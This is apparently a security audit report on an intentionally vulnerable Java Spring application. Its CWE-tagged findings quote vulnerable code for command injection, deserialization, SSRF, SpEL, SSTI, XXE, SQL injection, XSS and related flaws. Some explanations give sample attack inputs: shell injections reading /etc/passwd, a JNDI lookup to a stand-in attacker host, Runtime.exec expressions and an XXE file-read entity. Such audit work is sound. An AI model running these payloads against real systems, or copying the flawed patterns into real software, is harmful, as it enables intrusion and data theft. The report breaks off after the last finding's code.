
## src/main/java/org/joychou/RMI/Server.java

### [CRITICAL] Insecure Java RMI Configuration (Deserialization Vulnerability)
- **File**: `src/main/java/org/joychou/RMI/Server.java`:20
- **CWE**: CWE-502
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
```
- **Explanation**: The code creates a Java RMI registry on port 1099 without any security manager or authentication. Java RMI relies on Java serialization for communication. If the server's classpath contains classes with dangerous methods (e.g., `readObject` implementations that execute commands, or libraries like Commons Collections, Spring, etc.), an attacker can send a malicious serialized object to the RMI registry or the bound remote object. This leads to Remote Code Execution (RCE). This is a classic "Insecure Deserialization" vulnerability inherent to unsecured RMI configurations.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via Unsanitized User Input
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInject` method directly concatenates the user-supplied `filepath` parameter into a shell command string executed via `sh -c`. An attacker can inject arbitrary shell commands by providing a payload such as `/tmp; cat /etc/passwd` or using command substitution like `$(whoami)`. This allows remote code execution (RCE) with the privileges of the application process.

### [CRITICAL] OS Command Injection via HTTP Host Header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInjectHost` method retrieves the `Host` header from the HTTP request and directly concatenates it into a `curl` command executed via `sh -c`. Since the `Host` header is fully controlled by the client, an attacker can inject arbitrary commands (e.g., `localhost; cat /etc/passwd`) to achieve remote code execution.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The application reflects the `Origin` header directly into the `Access-Control-Allow-Origin` response header and enables `Access-Control-Allow-Credentials`. This allows any malicious website to make cross-origin requests with the victim's cookies (session hijacking) and read the response data, leading to sensitive information disclosure or account takeover.

### [MEDIUM] CORS Misconfiguration with Wildcard Origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
        response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin` to `*`. While this does not allow sending credentials (cookies), it allows any website to read the response data from this endpoint. If the endpoint returns sensitive information that does not require authentication, this leads to information disclosure.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Deserialization via Java Native Serialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The application deserializes data from a user-controlled cookie (`rememberMe`) using Java's native `ObjectInputStream` without any validation or filtering. An attacker can craft a malicious serialized object (e.g., using tools like `ysoserial` with Commons Collections gadgets) and send it in the cookie. When `readObject()` is called, the malicious code executes, leading to Remote Code Execution (RCE).

### [CRITICAL] Insecure Deserialization via Jackson `enableDefaultTyping`
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `ObjectMapper` is configured with `enableDefaultTyping()`, which allows Jackson to deserialize arbitrary classes specified in the JSON payload. This is a well-known vulnerability vector. An attacker can provide a JSON payload containing a malicious class name (e.g., `org.jsecurity.realm.jndi.JndiRealmFactory` as hinted in the comments) to trigger JNDI injection or other gadget chain attacks, resulting in Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Deserialization via Fastjson AutoType
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
              // 将post提交的string转换为json
              JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The application uses `JSON.parseObject(params)` to deserialize user-controlled input from the HTTP request body. By default, older versions of Fastjson (or if `Feature.SupportAutoType` is enabled globally or via specific configurations not shown but implied by the vulnerability context) allow "AutoType" deserialization. This enables attackers to specify arbitrary Java classes via the `@type` field in the JSON payload. As demonstrated in the `main` method (lines 30-34), an attacker can exploit this to instantiate dangerous classes like `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` and execute arbitrary code (RCE) by providing malicious bytecode. This leads to full system compromise.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method directly concatenates the user-supplied `file.getOriginalFilename()` with the upload directory path without sanitization. An attacker can provide a filename containing path traversal sequences (e.g., `../../etc/passwd` or `../webapps/ROOT/shell.jsp`) to write files to arbitrary locations on the server's filesystem. This can lead to remote code execution (if writing to a web-accessible directory or cron job) or denial of service (overwriting critical system files).

### [HIGH] Path Traversal in Picture Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Similar to the previous vulnerability, the `uploadPicture` method uses `multifile.getOriginalFilename()` directly in the file path construction. Although there are checks for file extension and MIME type, these checks do not prevent path traversal characters (like `../`) from being included in the filename. An attacker can upload a file with a valid image extension (e.g., `../../shell.jsp.jpg`) that passes the validation but writes the file outside the intended upload directory.

### [MEDIUM] Race Condition / TOCTOU in File Validation
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:93`
- **CWE**: CWE-367
- **Evidence**:
```java
File excelFile = convert(multifile);
// ... validation logic ...
if (!isImageFlag) {
    logger.error("[-] File is not Image");
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
// ...
try {
    // Get the file and save it somewhere
    byte[] bytes = multifile.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
    Files.write(path, bytes);
}
```
- **Explanation**: The code first converts the uploaded file to a temporary file (`convert`) to validate its content (`isImage`). If validation passes, it writes the original bytes to the final destination. However, the `convert` method writes to a random path, while the final write uses the original filename. More critically, if an attacker can manipulate the file system or if the `MultipartFile` implementation allows concurrent modification (less likely in standard Spring but possible in specific configurations), or simply due to the logic flaw where the validated file is not the one being saved (the validated file is `excelFile` from `convert`, but the saved file is from `multifile.getBytes()`), there is a disconnect. While `MultipartFile` is usually immutable, the primary issue here is that the validation is performed on a copy, and the final write uses the original filename which might be different or manipulated in a way that bypasses the intent of the validation if the filename itself is used for path traversal (as noted above). A more direct race condition exists if the `convert` file is deleted or modified between validation and the final write, but the main risk is the logic separation. However, the most significant issue is that the validation checks the *content* of the file uploaded, but the *filename* used for the final write is not sanitized, allowing the path traversal mentioned above. The TOCTOU aspect is less critical than the path traversal but highlights poor design.

### [LOW] Information Disclosure via Error Messages
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:106`
- **CWE**: CWE-209
- **Evidence**:
```java
logger.error("[-] Suffix error: " + Suffix);
```
- **Explanation**: The application logs the file suffix provided by the user. While this is logged server-side, if log files are exposed or if this information is reflected in a verbose error response (though here it returns a generic string), it could aid attackers in fingerprinting the application's validation logic. More importantly, the `logger.error` calls in other places (e.g., line 70, 147) log exception details which might contain stack traces or file paths, potentially leaking internal directory structures if logs are accessible.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT Signature Verification Bypass (Algorithm Confusion / None)
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347
- **Evidence**:
```java
        String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
```
- **Explanation**: The application retrieves a JWT from a user-controlled cookie (`USER_COOKIE`) and passes it directly to `JwtUtils.getNicknameByJavaJwt` to extract the user identity. In many Java JWT libraries (such as older versions of `io.jsonwebtoken` or custom implementations), if the library does not strictly enforce the expected signing algorithm (e.g., HS256) or fails to reject the `alg: none` header, an attacker can forge a JWT with an unsigned payload. By crafting a token with `{"alg":"none"}` and a payload containing a valid username (e.g., `admin`), the attacker can bypass authentication and impersonate any user. The impact is a complete break of authentication and authorization controls.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell (JNDI Injection)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The application passes user-controlled input (`token`) directly to the Log4j logger. If the application uses a vulnerable version of Log4j 2 (specifically versions < 2.15.0, or < 2.17.0 for full mitigation), the logger will interpret JNDI lookup strings (e.g., `${jndi:ldap://attacker.com/exploit}`) within the log message. This allows an attacker to trigger a JNDI lookup, potentially leading to Remote Code Execution (RCE) by loading malicious classes from a remote LDAP or RMI server.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
```
- **Explanation**: The endpoint `/path_traversal/vul` accepts a user-supplied `filepath` parameter and passes it directly to `getImgBase64`, which uses it to construct a `File` object and read its contents. There is no validation or sanitization of the input path. An attacker can use directory traversal sequences (e.g., `../../etc/passwd`) to read arbitrary files from the server's filesystem, leading to sensitive information disclosure.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via Unsafe Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint directly passes user-controlled input from the HTTP request body to the QLExpress engine's `execute` method without any sanitization or sandboxing. QLExpress allows invoking Java methods and creating objects. As demonstrated in the code comments (lines 16-18), an attacker can craft a malicious expression to instantiate a `URLClassLoader`, load a remote class, and execute arbitrary code on the server, leading to full Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
Process p = run.exec(cmd);
```
- **Explanation**: The `CommandExec` method takes a user-supplied `cmd` parameter directly from the HTTP request and passes it to `Runtime.getRuntime().exec()`. This allows an attacker to execute arbitrary operating system commands on the server by providing malicious input in the `cmd` query parameter.

### [CRITICAL] Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `processBuilder` method constructs a shell command using `/bin/sh -c` with the user-supplied `cmd` parameter. This allows an attacker to inject arbitrary shell commands and execute them on the underlying operating system.

### [CRITICAL] Remote Code Execution via Script Engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsEngine` method takes a `jsurl` parameter, formats it into a JavaScript `load()` command, and evaluates it using a Nashorn/JavaScript script engine. An attacker can provide a URL pointing to a malicious JavaScript file that executes arbitrary Java code (e.g., via `java.lang.Runtime`), leading to remote code execution.

### [CRITICAL] Insecure Deserialization via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: The `yarm` method uses the default `Yaml` constructor to deserialize user-supplied `content`. SnakeYAML's default constructor allows arbitrary object instantiation via YAML tags (e.g., `!!javax.script.ScriptEngineManager`). An attacker can craft a malicious YAML payload to instantiate dangerous classes and achieve remote code execution.

### [CRITICAL] Remote Code Execution via Groovy Shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `groovyshell` method evaluates user-supplied `content` as Groovy code. Groovy has extensive access to the Java runtime and OS commands. An attacker can send a payload like `"open -a Calculator".execute()` or more dangerous commands to achieve remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` parameter from the HTTP request is directly concatenated into the SQL query string without sanitization or parameterization. An attacker can inject arbitrary SQL commands (e.g., `' OR '1'='1` or `'; DROP TABLE users; --`) to bypass authentication, extract sensitive data from the database, or modify/delete data.

### [CRITICAL] SQL Injection via Incorrect PreparedStatement Usage
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL query string is constructed via string concatenation before being passed to `prepareStatement`. This defeats the purpose of prepared statements, as the injection occurs during the query construction phase. The attacker can still inject arbitrary SQL code through the `username` parameter.

### [CRITICAL] SQL Injection via MyBatis Dynamic SQL (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The controller passes user-controlled input directly to a MyBatis mapper method named `findByUserNameVuln01`. Based on the method name and common MyBatis vulnerabilities, this likely uses `${}` interpolation in the XML mapper or annotation, which performs direct string substitution instead of parameterized binding (`#{}`). This allows attackers to inject SQL commands via the `username` parameter.

### [CRITICAL] SQL Injection via MyBatis Dynamic SQL (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: Similar to `vuln01`, the `username` parameter is passed to a mapper method likely vulnerable to SQL injection due to unsafe string interpolation (e.g., using `${}` in MyBatis). The comment indicates a `LIKE` clause is involved, which is often vulnerable if not properly parameterized.

### [CRITICAL] SQL Injection via MyBatis Order By Clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is passed directly to a MyBatis mapper method. Order By clauses are frequently vulnerable to SQL injection because they cannot be parameterized using standard `#{}` placeholders in MyBatis. If the mapper uses `${sort}` to inject the column name or direction, an attacker can manipulate the query structure (e.g., `id desc--` or `id; DROP TABLE users`) to execute arbitrary SQL.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in URLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The endpoint accepts a user-controlled `url` parameter and passes it directly to `HttpUtils.URLConnection` without any validation or sanitization. As noted in the code comments, this method supports protocols like `file`, `ftp`, and `jar`. An attacker can exploit this to read local files (e.g., `file:///etc/passwd`) or access internal services, leading to sensitive data disclosure or internal network scanning.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in HttpURLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Similar to the previous vulnerability, this endpoint passes the user-supplied `url` directly to `HttpUtils.HttpURLConnection` without validation. This allows attackers to force the server to make arbitrary HTTP requests to internal or external resources, potentially bypassing firewalls or accessing internal metadata services.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        // ...
        URL u = new URL(url);
        // ...
        inputStream = u.openStream(); // send request
        // ...
    }
```
- **Explanation**: The `openStream` endpoint creates a `java.net.URL` object from the user-controlled `url` parameter and calls `openStream()`. This method supports various protocols including `file`. An attacker can use this to read arbitrary files from the server's filesystem (e.g., `file:///etc/passwd`) and have the content streamed back in the HTTP response, resulting in critical information disclosure.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in HttpAsyncClients
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: This endpoint passes the user-controlled `url` directly to `HttpUtils.HttpAsyncClients` without any security checks. This allows an attacker to perform SSRF attacks, potentially accessing internal network resources or external services on behalf of the server.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in RestTemplate
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `RestTemplateUrlBanRedirects` endpoint accepts a `url` parameter and passes it to `httpService.RequestHttpBanRedirects`. Without visible validation in the controller, this likely results in an SSRF vulnerability where the server makes requests to attacker-controlled URLs.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in RestTemplate
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: Similar to `vuln1`, this endpoint passes the user-controlled `url` to `httpService.RequestHttp`. If `RequestHttp` does not perform strict validation, this endpoint is vulnerable to SSRF, allowing attackers to probe internal networks or access external resources.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in Hutool HttpUtil
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The endpoint uses `cn.hutool.http.HttpUtil.get(url)` with a user-controlled `url`. Hutool's `HttpUtil` does not inherently prevent SSRF if the URL is not validated. An attacker can supply internal IPs or malicious external URLs, causing the server to make unintended requests.

### [HIGH] DNS Rebinding SSRF Bypass
- **File**: `src/main/java/org/joychou/controller/SSRF.java:309`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: This endpoint attempts to mitigate SSRF using `SecurityUtil.checkSSRFWithoutRedirect`. However, it explicitly sets `networkaddress.cache.negative.ttl` to `0`, which disables DNS caching. This configuration makes the application highly susceptible to DNS Rebinding attacks. An attacker can configure a domain to resolve to a safe IP during the validation check (`checkSSRFWithoutRedirect`) and then to a malicious internal IP (e.g., `127.0.0.1`) during the actual request (`HttpUtil.get`), bypassing the security check.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) in Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java`:37
- **CWE**: CWE-1336
- **Evidence**:
```java
        Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The application directly passes the user-controlled `template` parameter from the HTTP request to `Velocity.evaluate()`. Apache Velocity templates allow the execution of arbitrary Java code via reflection and standard Java classes (e.g., `java.lang.Runtime`). An attacker can craft a malicious template string (as demonstrated in the code comments) to execute arbitrary system commands on the server, leading to Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The application directly passes user-controlled input (`value`) to the Spring Expression Language (SpEL) parser and evaluates it using the default `StandardEvaluationContext` (implicitly used when no context is provided). This allows an attacker to inject arbitrary SpEL expressions. By using the `T()` operator to access Java classes, an attacker can instantiate `java.lang.Runtime` and execute arbitrary system commands, leading to Remote Code Execution (RCE). For example, a payload like `T(java.lang.Runtime).getRuntime().exec('calc')` would execute the calculator application on the server.

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: Similar to `vuln1`, this endpoint evaluates user-controlled input as a SpEL expression. Although it uses `TemplateParserContext` (which requires the expression to be wrapped in `#{...}`), it explicitly creates a `StandardEvaluationContext`. This context grants full access to the Java type system, allowing attackers to invoke arbitrary methods and execute system commands via RCE. An attacker can exploit this by sending a payload such as `#{T(java.lang.Runtime).getRuntime().exec('calc')}`.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `redirect` method takes a user-supplied `url` parameter and directly concatenates it with the Spring MVC `redirect:` prefix. This allows an attacker to craft a URL that redirects the user to an arbitrary external site (e.g., a phishing page). Since there is no validation or whitelist check on the `url` parameter, this constitutes an Open Redirect vulnerability.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/setHeader")
    @ResponseBody
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `setHeader` method retrieves the `url` parameter from the request and sets it directly as the `Location` header in the HTTP response with a 301 status code. This allows an attacker to redirect users to any external domain, facilitating phishing attacks or bypassing security controls that rely on same-origin policies.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/sendRedirect")
    @ResponseBody
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: The `sendRedirect` method uses `response.sendRedirect(url)` with a user-controlled `url` parameter. Without validation, this allows attackers to redirect victims to malicious external sites. This is a classic Open Redirect vulnerability.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method takes user input from the `xss` parameter and returns it directly in the HTTP response body without any sanitization or encoding. Since the response is returned as plain text (or potentially interpreted as HTML depending on the client's MIME type handling and browser sniffing), an attacker can inject arbitrary JavaScript code via the URL parameter. When a victim visits the crafted URL, the script executes in their browser context, allowing for session hijacking, defacement, or phishing.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `store` method accepts user input and stores it directly into a cookie named `xss` without validation or encoding. While setting a cookie itself doesn't execute code, this is the first step of a Stored XSS attack. The vulnerability is realized when the application later reads this cookie and renders it unsafely (as seen in the `show` method). An attacker can trick a victim into visiting this endpoint with a malicious payload, which then persists in the victim's browser.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie Retrieval
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `show` method retrieves the `xss` cookie value and returns it directly in the response body without any sanitization or encoding. This completes the Stored XSS attack chain initiated by the `store` method. If a victim has previously visited the `store` endpoint with a malicious payload (or if the attacker can set the cookie via other means), visiting this `show` endpoint will execute the injected JavaScript in the victim's browser.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure Deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The application uses XStream to deserialize XML data provided by the user (`request`). Crucially, it explicitly disables security restrictions by adding `AnyTypePermission.ANY`. This allows the deserializer to instantiate any Java class available on the classpath. An attacker can craft a malicious XML payload that instantiates dangerous classes (such as `java.lang.Runtime` or `javax.script.ScriptEngineManager`) to execute arbitrary commands on the server, leading to full Remote Code Execution.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The application parses user-supplied XML input using `XMLReaderFactory` without disabling external entity resolution or DTD processing. An attacker can inject a malicious XML payload containing an external entity reference (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read arbitrary files from the server's filesystem or perform Server-Side Request Forgery (SSRF) attacks.

### [CRITICAL] XML External Entity (XXE) Injection in SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilder` from JDOM2 is instantiated with default settings, which allow external entity resolution. Parsing untrusted XML input with this configuration allows attackers to exploit XXE vulnerabilities to access local files or internal network resources.

### [CRITICAL] XML External Entity (XXE) Injection in SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `SAXReader` from dom4j is used to parse user input without disabling DTDs or external entities. This configuration is vulnerable to XXE attacks, allowing attackers to read sensitive files or conduct SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
